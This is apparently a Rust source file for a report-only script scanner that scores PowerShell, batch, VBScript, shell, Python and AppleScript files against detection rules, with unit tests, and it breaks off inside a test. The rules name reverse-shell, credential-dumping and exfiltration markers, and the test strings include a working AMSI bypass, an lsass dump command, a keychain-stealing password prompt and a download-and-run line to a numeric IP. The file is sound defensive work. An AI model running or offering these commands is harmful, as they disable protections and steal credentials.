//! Script check (technical name: script content inspection, `script_check`; sprint F11).
//!
//! Reads the text of a script (PowerShell, batch, VBScript, Windows JScript, HTA, shell, Python,
//! AppleScript) and looks for the signs attacks leave: blobs that are decoded and then run,
//! download-and-run lines, switching off security tools, deleting shadow copies, reading saved
//! browser passwords, dumping lsass, and setting up autostart. Each sign is one row of [`RULES`]
//! with a plain reason and a weight; a script is reported only when its total reaches
//! [`FLAG_SCORE`], so one ordinary admin command on its own is never enough.
//!
//! Report only, always: it never runs, moves, changes or deletes anything. It reads at most
//! [`MAX_READ_BYTES`] of a file and stops after [`TIME_BUDGET`]. Off unless the owner switches on
//! "Script and document check" (`script_doc_check_enabled`, shared with the document check).

use crate::config::{AppConfig, Engine};
use crate::quarantine::{self, Severity, ThreatEvent};
use std::collections::HashMap;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{Duration, Instant};

/// The event type in the activity log.
pub const THREAT_TYPE: &str = "SCRIPT_SUSPECT";
/// At most this much of a script is read (a real script is far smaller).
pub const MAX_READ_BYTES: u64 = 2 * 1024 * 1024;
/// Checking one script stops after this long; what was found by then still counts.
pub const TIME_BUDGET: Duration = Duration::from_secs(2);
/// How much of a `.js` file is read to find Windows Script Host markers before the rest is read.
const JS_MARKER_BYTES: u64 = 64 * 1024;
/// A script is reported from this total weight on.
pub const FLAG_SCORE: u32 = 60;
/// The same script content at the same place is reported once in this window (a watcher sees
/// several writes for one save).
const REPEAT_WINDOW: Duration = Duration::from_secs(600);
const MAX_REMEMBERED: usize = 4096;

/// Which kind of script a file is, from its extension (and, for `.js`, its content).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ScriptKind {
    PowerShell,
    Batch,
    VbScript,
    JScript,
    Hta,
    Shell,
    Python,
    AppleScript,
}

const PS: u16 = 1;
const BAT: u16 = 1 << 1;
const VBS: u16 = 1 << 2;
const JS: u16 = 1 << 3;
const HTA: u16 = 1 << 4;
const SH: u16 = 1 << 5;
const PY: u16 = 1 << 6;
const AS: u16 = 1 << 7;
/// Windows Script Host languages (and HTA, which runs them).
const WSH: u16 = VBS | JS | HTA;
/// Everything that runs on Windows and can start PowerShell or cmd.
const WIN: u16 = PS | BAT | WSH;
const ANY: u16 = WIN | SH | PY | AS;

impl ScriptKind {
    /// The kind a path's extension names. `.js` only counts with Windows Script Host content
    /// (see [`ScriptKind::confirm`]): web and Node code is not checked.
    pub fn from_path(path: &Path) -> Option<Self> {
        let ext = path.extension()?.to_string_lossy().to_ascii_lowercase();
        Some(match ext.as_str() {
            "ps1" | "psm1" => ScriptKind::PowerShell,
            "bat" | "cmd" => ScriptKind::Batch,
            "vbs" | "vbe" => ScriptKind::VbScript,
            "js" | "jse" => ScriptKind::JScript,
            "hta" => ScriptKind::Hta,
            "sh" | "command" => ScriptKind::Shell,
            "py" => ScriptKind::Python,
            "scpt" | "applescript" => ScriptKind::AppleScript,
            _ => return None,
        })
    }

    /// False for a `.js` file that is ordinary web or Node code (no Windows Script Host objects).
    fn confirm(self, path: &Path, lower: &str) -> bool {
        let jse = path
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("jse"));
        self != ScriptKind::JScript
            || jse
            || ["wscript.", "activexobject", "getobject(", "wsh."]
                .iter()
                .any(|marker| lower.contains(marker))
    }

    fn bit(self) -> u16 {
        match self {
            ScriptKind::PowerShell => PS,
            ScriptKind::Batch => BAT,
            ScriptKind::VbScript => VBS,
            ScriptKind::JScript => JS,
            ScriptKind::Hta => HTA,
            ScriptKind::Shell => SH,
            ScriptKind::Python => PY,
            ScriptKind::AppleScript => AS,
        }
    }

    /// Plain name for messages.
    pub fn name(self) -> &'static str {
        match self {
            ScriptKind::PowerShell => "PowerShell script",
            ScriptKind::Batch => "batch file",
            ScriptKind::VbScript => "VBScript",
            ScriptKind::JScript => "Windows JScript",
            ScriptKind::Hta => "HTML application (HTA)",
            ScriptKind::Shell => "shell script",
            ScriptKind::Python => "Python script",
            ScriptKind::AppleScript => "AppleScript",
        }
    }
}

/// What a rule looks for. Words are matched without regard to case; a word that starts or ends
/// with a letter or digit must stand alone there (so `iex` does not match inside `aliexpress`).
#[derive(Debug, Clone, Copy)]
pub enum Pattern {
    /// One line holds at least one word from every group.
    Line(&'static [&'static [&'static str]]),
    /// The script holds at least one word from every group, anywhere.
    Anywhere(&'static [&'static [&'static str]]),
    /// These words appear at least this many times in total (character-code tricks and the like).
    Count(&'static [&'static str], usize),
    /// One unbroken run of base64 characters at least this long (a packed blob).
    LongBase64(usize),
    /// At least this many PowerShell backticks inside words on one line (`i`e`x`).
    Backticks(usize),
    /// An http address that is a public numeric IP address instead of a name.
    RawIpUrl,
}

/// One sign: its id, the plain reason shown to people, the pattern, its weight and the script
/// kinds it applies to. `except`: the rule does not count when one of these words is on the
/// matching line (for [`Pattern::Line`]) or in the script (otherwise).
#[derive(Debug, Clone, Copy)]
pub struct Rule {
    pub id: &'static str,
    pub reason: &'static str,
    pub pattern: Pattern,
    pub weight: u32,
    pub kinds: u16,
    pub except: &'static [&'static str],
}

const DOWNLOADERS: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "downloaddata",
    "invoke-webrequest",
    "invoke-restmethod",
    "iwr",
    "irm",
    "wget",
    "curl",
    "net.webclient",
    "start-bitstransfer",
    "bitsadmin",
    "urlopen",
    "urllib.request",
    "requests.get",
    "msxml2.xmlhttp",
    "msxml2.serverxmlhttp",
    "microsoft.xmlhttp",
    "winhttp.winhttprequest",
];
const RUNNERS: &[&str] = &[
    "iex",
    "invoke-expression",
    "| sh",
    "|sh",
    "| bash",
    "|bash",
    "| zsh",
    "| python",
    "| python3",
    "| powershell",
    "| pwsh",
    "exec(",
    "eval(",
];
/// VBScript's own "run this text as code" statements. Kept apart from [`RUNNERS`] so a database
/// call such as Python's `cursor.execute(` never counts as running code.
const VBS_RUNNERS: &[&str] = &["execute", "executeglobal"];
const DECODERS: &[&str] = &[
    "frombase64string",
    "base64 -d",
    "base64 --decode",
    "b64decode",
    "atob(",
    "certutil -decode",
    "marshal.loads",
    "zlib.decompress",
    "gzipstream",
    "deflatestream",
];
const SECURITY_SERVICES: &[&str] = &[
    "windefend",
    "wdnissvc",
    "wdfilter",
    "wscsvc",
    "securityhealthservice",
    "msmpeng",
    "mpssvc",
];

/// The rules, as data. Weights: 60 is enough on its own (a step almost no honest script takes);
/// lower weights only count together with other signs.
pub const RULES: &[Rule] = &[
    // Switching off security tools.
    Rule {
        id: "defender_realtime_off",
        reason: "turns off Microsoft Defender's real-time protection",
        pattern: Pattern::Line(&[
            &["set-mppreference"],
            &[
                "-disablerealtimemonitoring",
                "-disablebehaviormonitoring",
                "-disableioavprotection",
                "-disablescriptscanning",
                "-disableblockatfirstseen",
            ],
        ]),
        weight: 60,
        kinds: WIN,
        except: &["$false"],
    },
    Rule {
        id: "defender_exclusion",
        reason: "tells Microsoft Defender to stop checking a folder, program or file type",
        pattern: Pattern::Line(&[
            &["add-mppreference"],
            &["-exclusionpath", "-exclusionprocess", "-exclusionextension"],
        ]),
        weight: 35,
        kinds: WIN,
        except: &[],
    },
    Rule {
        id: "security_service_stopped",
        reason: "stops or disables a Windows security service",
        pattern: Pattern::Line(&[
            &[
                "stop-service",
                "set-service",
                "sc stop",
                "sc.exe stop",
                "sc config",
                "sc.exe config",
                "sc delete",
                "net stop",
                "taskkill",
            ],
            SECURITY_SERVICES,
        ]),
        weight: 50,
        kinds: WIN,
        except: &["start= auto", "start=auto", "-startuptype automatic"],
    },
    Rule {
        id: "amsi_bypass",
        reason: "tries to switch off Windows' script scanning (AMSI)",
        pattern: Pattern::Anywhere(&[&["amsiinitfailed", "amsiscanbuffer", "amsicontext"]]),
        weight: 60,
        kinds: WIN,
        except: &[],
    },
    Rule {
        id: "shadow_copies_deleted",
        reason: "deletes Windows' backup copies of files (shadow copies), as ransomware does",
        pattern: Pattern::Line(&[
            &["vssadmin", "shadowcopy", "win32_shadowcopy"],
            &["delete", "resize shadowstorage"],
        ]),
        weight: 60,
        kinds: WIN,
        // A backup job that trims only the oldest copy is housekeeping, not ransomware.
        except: &["/oldest"],
    },
    Rule {
        id: "backups_deleted",
        reason: "deletes the Windows backup catalog or turns off startup repair",
        pattern: Pattern::Line(&[
            &["wbadmin", "bcdedit"],
            &[
                "delete catalog",
                "delete systemstatebackup",
                "recoveryenabled no",
                "ignoreallfailures",
            ],
        ]),
        weight: 50,
        kinds: WIN,
        except: &[],
    },
    Rule {
        id: "event_logs_cleared",
        reason: "clears Windows' event logs (hides what happened)",
        pattern: Pattern::Line(&[&["wevtutil cl", "wevtutil clear-log", "clear-eventlog"]]),
        weight: 40,
        kinds: WIN,
        except: &[],
    },
    Rule {
        id: "firewall_off",
        reason: "turns off the firewall",
        pattern: Pattern::Line(&[
            &["advfirewall", "set-netfirewallprofile", "socketfilterfw"],
            &["state off", "-enabled false", "--setglobalstate off"],
        ]),
        weight: 35,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "gatekeeper_off",
        reason: "turns off the Mac's app safety check (Gatekeeper)",
        pattern: Pattern::Line(&[&["spctl"], &["--master-disable", "--global-disable"]]),
        weight: 40,
        kinds: SH | AS | PY,
        except: &[],
    },
    // Taking passwords.
    Rule {
        id: "credential_tool",
        reason: "names a well-known password-stealing tool (Mimikatz)",
        pattern: Pattern::Anywhere(&[&[
            "mimikatz",
            "invoke-mimikatz",
            "sekurlsa::",
            "lsadump::",
            "kerberos::golden",
        ]]),
        weight: 60,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "lsass_dump",
        reason: "copies the memory of the Windows sign-in process (lsass), where passwords live",
        pattern: Pattern::Line(&[
            &["lsass"],
            &["minidump", "procdump", "comsvcs", ".dmp", "out-minidump"],
        ]),
        weight: 60,
        kinds: WIN | PY,
        except: &[],
    },
    Rule {
        id: "browser_passwords",
        reason: "reads the files where web browsers keep saved passwords",
        pattern: Pattern::Anywhere(&[&[
            "login data",
            "logins.json",
            "key4.db",
            "login.keychain-db",
        ]]),
        weight: 35,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "browser_key",
        reason: "unlocks the key a web browser uses to protect saved passwords",
        pattern: Pattern::Anywhere(&[
            &["local state", "chrome safe storage"],
            &[
                "encrypted_key",
                "cryptunprotectdata",
                "protecteddata]::unprotect",
                "win32crypt",
                "find-generic-password",
            ],
        ]),
        weight: 35,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "keychain_dump",
        reason: "dumps the Mac keychain (saved passwords)",
        pattern: Pattern::Line(&[&["security dump-keychain"]]),
        weight: 50,
        kinds: SH | AS | PY,
        except: &[],
    },
    Rule {
        id: "fake_password_prompt",
        reason: "shows a password box with hidden typing, as Mac password stealers do",
        pattern: Pattern::Anywhere(&[&["display dialog"], &["hidden answer"]]),
        weight: 50,
        kinds: SH | AS | PY,
        except: &[],
    },
    Rule {
        id: "chat_drop",
        reason: "sends data to a Discord or Telegram chat robot, as many stealers do",
        pattern: Pattern::Anywhere(&[&["discord.com/api/webhooks", "api.telegram.org/bot"]]),
        weight: 25,
        kinds: ANY,
        except: &[],
    },
    // Downloading and running.
    Rule {
        id: "download_and_run",
        reason: "downloads something from the internet and runs it straight away",
        pattern: Pattern::Line(&[DOWNLOADERS, RUNNERS]),
        weight: 40,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "script_dropper",
        reason: "downloads a file, saves it and starts it (a typical script dropper)",
        pattern: Pattern::Anywhere(&[
            &[
                "msxml2.xmlhttp",
                "msxml2.serverxmlhttp",
                "microsoft.xmlhttp",
                "winhttp.winhttprequest",
            ],
            &["adodb.stream", ".savetofile"],
            &[".run", ".shellexecute", ".exec"],
        ]),
        weight: 50,
        kinds: WSH,
        except: &[],
    },
    Rule {
        id: "lolbin_remote_code",
        reason: "uses a built-in Windows tool to fetch or run code from elsewhere",
        pattern: Pattern::Line(&[
            &["mshta", "regsvr32", "rundll32", "certutil"],
            &[
                "http://",
                "https://",
                "javascript:",
                "vbscript:",
                "scrobj.dll",
                "-urlcache",
            ],
        ]),
        weight: 40,
        kinds: WIN,
        except: &[],
    },
    Rule {
        id: "raw_ip_address",
        reason: "contacts a bare internet address (numbers instead of a name)",
        pattern: Pattern::RawIpUrl,
        weight: 20,
        kinds: ANY,
        except: &[],
    },
    // Hiding and packing.
    Rule {
        id: "decode_and_run",
        reason: "decodes hidden text and then runs it",
        pattern: Pattern::Anywhere(&[DECODERS, RUNNERS]),
        weight: 45,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "decode_and_run_vbs",
        reason: "decodes hidden text and then runs it",
        pattern: Pattern::Anywhere(&[DECODERS, VBS_RUNNERS]),
        weight: 45,
        kinds: VBS | HTA,
        except: &[],
    },
    Rule {
        id: "encoded_command",
        reason: "starts PowerShell with a scrambled (encoded) command",
        pattern: Pattern::Line(&[
            &["powershell", "pwsh"],
            &["-encodedcommand", "-enc", "-ec", "-en", "-e"],
        ]),
        weight: 40,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "long_blob",
        reason: "carries a long block of encoded data",
        pattern: Pattern::LongBase64(400),
        weight: 25,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "char_codes",
        reason: "builds its text from character codes, a common way to hide commands",
        pattern: Pattern::Count(&["[char]", "chr(", "chrw(", "fromcharcode", "chr$("], 20),
        weight: 35,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "string_pieces",
        reason: "glues its commands together from many small pieces of text",
        pattern: Pattern::Count(&["'+'", "\"+\"", "' + '", "\" + \"", "\"&\""], 25),
        weight: 30,
        kinds: WIN | PY | SH,
        except: &[],
    },
    Rule {
        id: "batch_substrings",
        reason: "spells its commands out of pieces of other text (batch obfuscation)",
        pattern: Pattern::Count(&[":~"], 25),
        weight: 35,
        kinds: BAT,
        except: &[],
    },
    Rule {
        id: "backtick_words",
        reason: "breaks up command names with backticks so they are hard to read",
        pattern: Pattern::Backticks(6),
        weight: 30,
        kinds: PS,
        except: &[],
    },
    Rule {
        id: "hidden_window",
        reason: "starts a program with its window hidden",
        pattern: Pattern::Line(&[&[
            "-windowstyle hidden",
            "-w hidden",
            "-win hidden",
            "-window hidden",
        ]]),
        weight: 20,
        kinds: ANY,
        except: &[],
    },
    Rule {
        id: "temp_folder",
        reason: "works from a temporary folder",
        pattern: Pattern::Anywhere(&[&[
            "%temp%",
            "$env:temp",
            "\\appdata\\local\\temp",
            "gettempname",
            "getspecialfolder(2)",
        ]]),
        weight: 10,
        kinds: WIN,
        except: &[],
    },
    // Starting by itself.
    Rule {
        id: "run_key",
        reason: "makes something start by itself at sign-in (Run key in the registry)",
        pattern: Pattern::Line(&[
            &["currentversion\\run", "currentversion\\runonce"],
            &[
                "reg add",
                "reg.exe add",
                "new-itemproperty",
                "set-itemproperty",
                "regwrite",
                "setvalue",
                "setvalueex",
            ],
        ]),
        weight: 30,
        kinds: WIN | PY,
        except: &[],
    },
    Rule {
        id: "scheduled_task",
        reason: "creates a scheduled task",
        pattern: Pattern::Line(&[&["schtasks"], &["/create"]]),
        weight: 20,
        kinds: WIN | PY,
        except: &[],
    },
    Rule {
        id: "startup_folder",
        reason: "puts something in the Startup folder",
        pattern: Pattern::Anywhere(&[&["start menu\\programs\\startup", "shell:startup"]]),
        weight: 25,
        kinds: WIN | PY,
        except: &[],
    },
    Rule {
        id: "wmi_persistence",
        reason: "sets up a hidden WMI trigger that runs a command (a stealthy way to start itself)",
        pattern: Pattern::Anywhere(&[
            &["__eventfilter"],
            &["commandlineeventconsumer", "activescripteventconsumer"],
        ]),
        weight: 50,
        kinds: WIN,
        except: &[],
    },
    Rule {
        id: "launch_agent",
        reason: "installs a Mac launch agent so something starts by itself",
        pattern: Pattern::Anywhere(&[
            &["launchagents", "launchdaemons"],
            &["launchctl load", "launchctl bootstrap", "runatload"],
        ]),
        weight: 25,
        kinds: SH | AS | PY,
        except: &[],
    },
    Rule {
        id: "reverse_shell",
        reason: "opens a remote control connection (reverse shell)",
        pattern: Pattern::Anywhere(&[&[
            "/dev/tcp/",
            "nc -e /bin/sh",
            "nc -e /bin/bash",
            "ncat -e",
            "pty.spawn(\"/bin/sh\")",
            "pty.spawn(\"/bin/bash\")",
        ]]),
        weight: 50,
        kinds: SH | PY | AS,
        except: &[],
    },
];

/// One reason a script was scored.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hit {
    pub id: &'static str,
    pub reason: &'static str,
    pub weight: u32,
}

/// The result of checking one script's text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Verdict {
    pub kind: ScriptKind,
    pub score: u32,
    pub hits: Vec<Hit>,
    /// Only part of the file was read, or the time budget ran out.
    pub partial: bool,
}

impl Verdict {
    pub fn flagged(&self) -> bool {
        self.score >= FLAG_SCORE
    }

    /// The reasons in plain words, strongest first.
    pub fn reasons(&self) -> String {
        self.hits
            .iter()
            .map(|h| h.reason)
            .collect::<Vec<_>>()
            .join("; ")
    }
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

/// `needle` in `hay`, standing alone where the needle starts or ends with a letter or digit.
fn has_word(hay: &str, needle: &str) -> bool {
    let (h, n) = (hay.as_bytes(), needle.as_bytes());
    let (Some(&first), Some(&last)) = (n.first(), n.last()) else {
        return false;
    };
    hay.match_indices(needle).any(|(at, _)| {
        let before_ok = !is_word_byte(first) || at == 0 || !is_word_byte(h[at - 1]);
        let end = at + n.len();
        let after_ok = !is_word_byte(last) || end >= h.len() || !is_word_byte(h[end]);
        before_ok && after_ok
    })
}

fn any_word(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| has_word(hay, n))
}

fn all_groups(hay: &str, groups: &[&[&str]]) -> bool {
    groups.iter().all(|g| any_word(hay, g))
}

fn longest_base64_run(text: &str) -> usize {
    let (mut best, mut run, mut upper, mut lower, mut digit) = (0, 0, false, false, false);
    for b in text.bytes() {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            run += 1;
            upper |= b.is_ascii_uppercase();
            lower |= b.is_ascii_lowercase();
            digit |= b.is_ascii_digit();
            if upper && lower && digit {
                best = best.max(run);
            }
        } else {
            (run, upper, lower, digit) = (0, false, false, false);
        }
    }
    best
}

fn backticks_in_words(line: &str) -> usize {
    let b = line.as_bytes();
    (1..b.len().saturating_sub(1))
        .filter(|&i| {
            b[i] == b'`'
                && b[i - 1].is_ascii_alphabetic()
                && b[i + 1].is_ascii_alphabetic()
                // PowerShell escapes such as `n and `t are ordinary text.
                && !b"0abefnrtuv".contains(&b[i + 1])
        })
        .count()
}

/// A public numeric IPv4 address right after http:// or https://.
fn has_raw_ip_url(lower: &str) -> bool {
    lower.match_indices("http").any(|(at, _)| {
        let rest = &lower[at..];
        let rest = rest
            .strip_prefix("https://")
            .or_else(|| rest.strip_prefix("http://"));
        let Some(rest) = rest else {
            return false;
        };
        let host: String = rest
            .chars()
            .take_while(|c| c.is_ascii_digit() || *c == '.')
            .collect();
        let parts: Vec<u8> = host.split('.').filter_map(|p| p.parse().ok()).collect();
        if parts.len() != 4 || host.split('.').count() != 4 {
            return false;
        }
        let private = parts[0] == 10
            || parts[0] == 127
            || parts[0] == 0
            || (parts[0] == 192 && parts[1] == 168)
            || (parts[0] == 172 && (16..=31).contains(&parts[1]))
            || (parts[0] == 169 && parts[1] == 254);
        !private
    })
}

fn rule_matches(rule: &Rule, original: &str, lower: &str) -> bool {
    let excepted = |hay: &str| any_word(hay, rule.except);
    match rule.pattern {
        Pattern::Line(groups) => {
            // Cheap first: every group must appear somewhere before lines are looked at.
            all_groups(lower, groups)
                && lower
                    .lines()
                    .any(|line| all_groups(line, groups) && !excepted(line))
        }
        Pattern::Anywhere(groups) => all_groups(lower, groups) && !excepted(lower),
        Pattern::Count(needles, min) => {
            needles
                .iter()
                .map(|n| lower.matches(*n).count())
                .sum::<usize>()
                >= min
        }
        Pattern::LongBase64(min) => longest_base64_run(original) >= min,
        Pattern::Backticks(min) => original.lines().any(|l| backticks_in_words(l) >= min),
        Pattern::RawIpUrl => has_raw_ip_url(lower),
    }
}

/// Text from raw bytes: UTF-16 with a byte-order mark is decoded; anything else that holds NUL
/// bytes is not a text script (a compiled AppleScript, a program renamed) and gives `None`.
fn decode(bytes: &[u8]) -> Option<String> {
    let utf16 = |big: bool| {
        let units: Vec<u16> = bytes[2..]
            .chunks_exact(2)
            .map(|c| {
                if big {
                    u16::from_be_bytes([c[0], c[1]])
                } else {
                    u16::from_le_bytes([c[0], c[1]])
                }
            })
            .collect();
        String::from_utf16_lossy(&units)
    };
    if bytes.starts_with(&[0xFF, 0xFE]) {
        return Some(utf16(false));
    }
    if bytes.starts_with(&[0xFE, 0xFF]) {
        return Some(utf16(true));
    }
    let head = &bytes[..bytes.len().min(8192)];
    if head.contains(&0) {
        return None;
    }
    Some(String::from_utf8_lossy(bytes).into_owned())
}

/// Scores a script's text. Pure: reads nothing, runs nothing. `deadline`: stop looking at more
/// rules after this moment (the verdict is then marked partial).
pub fn inspect_text(kind: ScriptKind, text: &str, deadline: Instant) -> Verdict {
    let lower = text.to_ascii_lowercase();
    let mut hits = Vec::new();
    let mut partial = false;
    for rule in RULES.iter().filter(|r| r.kinds & kind.bit() != 0) {
        if Instant::now() > deadline {
            partial = true;
            break;
        }
        if rule_matches(rule, text, &lower) {
            hits.push(Hit {
                id: rule.id,
                reason: rule.reason,
                weight: rule.weight,
            });
        }
    }
    hits.sort_by(|a, b| b.weight.cmp(&a.weight));
    let score = hits.iter().map(|h| h.weight).sum::<u32>().min(100);
    Verdict {
        kind,
        score,
        hits,
        partial,
    }
}

/// Reads at most [`MAX_READ_BYTES`] of `path` (never following a link) and scores it. `None`
/// for anything that is not a script by its extension, cannot be read, or is not text.
pub fn inspect_file(path: &Path) -> Option<Verdict> {
    let kind = ScriptKind::from_path(path)?;
    let deadline = Instant::now() + TIME_BUDGET;
    let mut file = quarantine::open_nofollow(path).ok()?;
    let size = file.metadata().map(|m| m.len()).unwrap_or(0);
    let mut bytes = Vec::new();
    // sprint F11: a `.js` file is only a Windows script when its start says so, so web and
    // Node code (node_modules) costs one small read, not a full one.
    if kind == ScriptKind::JScript {
        (&mut file)
            .take(JS_MARKER_BYTES)
            .read_to_end(&mut bytes)
            .ok()?;
        let head = decode(&bytes)?;
        if !kind.confirm(path, &head.to_ascii_lowercase()) {
            return None;
        }
    }
    let rest = MAX_READ_BYTES.saturating_sub(bytes.len() as u64);
    file.take(rest).read_to_end(&mut bytes).ok()?;
    let text = decode(&bytes)?;
    let mut verdict = inspect_text(kind, &text, deadline);
    verdict.partial |= size > MAX_READ_BYTES;
    Some(verdict)
}

/// FNV-1a over the reasons and score: the same finding for the same file is reported once.
fn fingerprint(verdict: &Verdict) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for byte in verdict
        .hits
        .iter()
        .flat_map(|h| h.id.bytes())
        .chain(verdict.score.to_le_bytes())
    {
        hash ^= u64::from(byte);
        hash = hash.wrapping_mul(0x0100_0000_01b3);
    }
    hash
}

static REPORTED: Mutex<Option<HashMap<PathBuf, (u64, Instant)>>> = Mutex::new(None);

/// True the first time this finding is seen for this path within [`REPEAT_WINDOW`].
fn first_report(path: &Path, verdict: &Verdict) -> bool {
    let Ok(mut guard) = REPORTED.lock() else {
        return true;
    };
    let seen = guard.get_or_insert_with(HashMap::new);
    let print = fingerprint(verdict);
    if let Some((old, when)) = seen.get(path) {
        if *old == print && when.elapsed() < REPEAT_WINDOW {
            return false;
        }
    }
    if seen.len() >= MAX_REMEMBERED {
        seen.clear();
    }
    seen.insert(path.to_path_buf(), (print, Instant::now()));
    true
}

/// The hook engine.rs calls for every file it judges (live watching and on-demand scans). Does
/// nothing unless "Script and document check" is on and the file is a script. Never acts on
/// the file: a flagged script is only logged as a `SCRIPT_SUSPECT` event with its reasons.
/// Skips the never-scan list; inside a trusted work folder the event is recorded without a
/// notification. Returns the verdict that was reported, if one was.
pub fn check_and_report(cfg: &AppConfig, path: &Path) -> Option<Verdict> {
    // Cheapest first: this runs for every file a scan walks past.
    if ScriptKind::from_path(path).is_none()
        || !cfg.engine_enabled(Engine::ScriptDocCheck)
        || cfg.is_skipped(path)
    {
        return None;
    }
    let verdict = std::panic::catch_unwind(|| inspect_file(path)).ok()??;
    if !verdict.flagged() || !first_report(path, &verdict) {
        return None;
    }
    let work = cfg.in_work_folder(path);
    let mut event = ThreatEvent::new(
        THREAT_TYPE,
        Severity::Medium,
        path.display().to_string(),
        if work {
            "REPORTED only (in a trusted work folder); nothing was changed"
        } else {
            "REPORTED only; nothing was changed"
        },
        format!(
            "This {} looks suspicious (score {} of 100, reported from {}): {}{}",
            verdict.kind.name(),
            verdict.score,
            FLAG_SCORE,
            verdict.reasons(),
            if verdict.partial {
                " (only the first part was checked)"
            } else {
                ""
            }
        ),
    );
    event.quiet = work;
    quarantine::record_event(cfg, event);
    Some(verdict)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    fn far() -> Instant {
        Instant::now() + Duration::from_secs(60)
    }

    fn check(kind: ScriptKind, text: &str) -> Verdict {
        inspect_text(kind, text, far())
    }

    fn ids(v: &Verdict) -> Vec<&'static str> {
        v.hits.iter().map(|h| h.id).collect()
    }

    // Harmless stand-ins: each only imitates the text of a pattern. None is ever run, and the
    // addresses point nowhere real (documentation ranges and example.invalid).
    const BAD: &[(ScriptKind, &str, &str)] = &[
        (
            ScriptKind::PowerShell,
            "defender_realtime_off",
            "Set-MpPreference -DisableRealtimeMonitoring $true\nWrite-Host done",
        ),
        (
            ScriptKind::Batch,
            "shadow_copies_deleted",
            "@echo off\r\nvssadmin delete shadows /all /quiet\r\n",
        ),
        (
            ScriptKind::PowerShell,
            "credential_tool",
            "Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\"'",
        ),
        (
            ScriptKind::Batch,
            "lsass_dump",
            "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\lsass.dmp full",
        ),
        (
            ScriptKind::PowerShell,
            "amsi_bypass",
            "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
        ),
        (
            ScriptKind::AppleScript,
            "fake_password_prompt",
            "set pw to text returned of (display dialog \"Enter your password\" default answer \"\" with hidden answer)\ndo shell script \"cp ~/Library/Keychains/login.keychain-db /tmp/k\"",
        ),
    ];

    fn blob() -> String {
        // Not a real payload: a repeated harmless phrase, base64-shaped.
        "SGFybWxlc3MgdGVzdCB0ZXh0IG9ubHkgMTIz".repeat(16)
    }

    #[test]
    fn bad_stand_ins_are_flagged_with_plain_reasons() {
        for (kind, rule, text) in BAD {
            let v = check(*kind, text);
            assert!(v.flagged(), "{rule}: {v:?}");
            assert!(ids(&v).contains(rule), "{rule}: {v:?}");
            assert!(!v.reasons().is_empty());
        }
    }

    #[test]
    fn decoded_blob_that_is_run_is_flagged() {
        let ps = format!(
            "$b = '{}'\n$s = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))\nIEX $s",
            blob()
        );
        let v = check(ScriptKind::PowerShell, &ps);
        assert!(v.flagged(), "{v:?}");
        assert!(ids(&v).contains(&"decode_and_run") && ids(&v).contains(&"long_blob"));

        let sh = format!("echo {} | base64 -d | bash", blob());
        assert!(check(ScriptKind::Shell, &sh).flagged());

        let py = format!("import base64\nexec(base64.b64decode('{}'))", blob());
        assert!(check(ScriptKind::Python, &py).flagged());
    }

    #[test]
    fn a_database_call_is_not_running_decoded_code() {
        // An ordinary Python app: an icon kept as base64 text, and a database call.
        let py = format!(
            "import base64, sqlite3\nICON = '{}'\ndata = base64.b64decode(ICON)\ncon = sqlite3.connect('app.db')\ncur = con.cursor()\ncur.execute('CREATE TABLE IF NOT EXISTS t (x)')\n",
            blob()
        );
        let v = check(ScriptKind::Python, &py);
        assert!(!v.flagged(), "{v:?}");
        assert!(!ids(&v).contains(&"decode_and_run"), "{v:?}");
        assert!(!ids(&v).contains(&"decode_and_run_vbs"), "{v:?}");

        // VBScript's own Execute statements still count, in VBScript only.
        let vbs = "Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"certutil -decode a.txt b.txt\", 0, True\nExecuteGlobal CreateObject(\"Scripting.FileSystemObject\").OpenTextFile(\"b.txt\").ReadAll";
        assert!(ids(&check(ScriptKind::VbScript, vbs)).contains(&"decode_and_run_vbs"));
        assert!(!ids(&check(ScriptKind::Python, vbs)).contains(&"decode_and_run_vbs"));
    }

    #[test]
    fn the_short_encoded_command_switch_counts() {
        let bat = "powershell -nop -w hidden -e SQBFAFgA";
        assert!(ids(&check(ScriptKind::Batch, bat)).contains(&"encoded_command"));
        let plain = "powershell -ExecutionPolicy Bypass -File build.ps1 -Environment test";
        assert!(!ids(&check(ScriptKind::Batch, plain)).contains(&"encoded_command"));
    }

    #[test]
    fn hidden_download_and_run_is_flagged_but_a_plain_installer_line_is_not() {
        let hidden = "powershell -NoP -W Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')\"";
        let v = check(ScriptKind::Batch, hidden);
        assert!(v.flagged(), "{v:?}");
        // The documented one-line installers of common developer tools download and run too,
        // in plain sight: on their own they stay below the line.
        for line in [
            "irm https://get.example.invalid/install.ps1 | iex",
            "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.example.invalid/install.ps1'))",
        ] {
            let v = check(ScriptKind::PowerShell, line);
            assert!(!v.flagged(), "{line}: {v:?}");
        }
        let v = check(
            ScriptKind::Shell,
            "curl -fsSL https://sh.example.invalid/install.sh | sh -s -- -y",
        );
        assert!(!v.flagged(), "{v:?}");
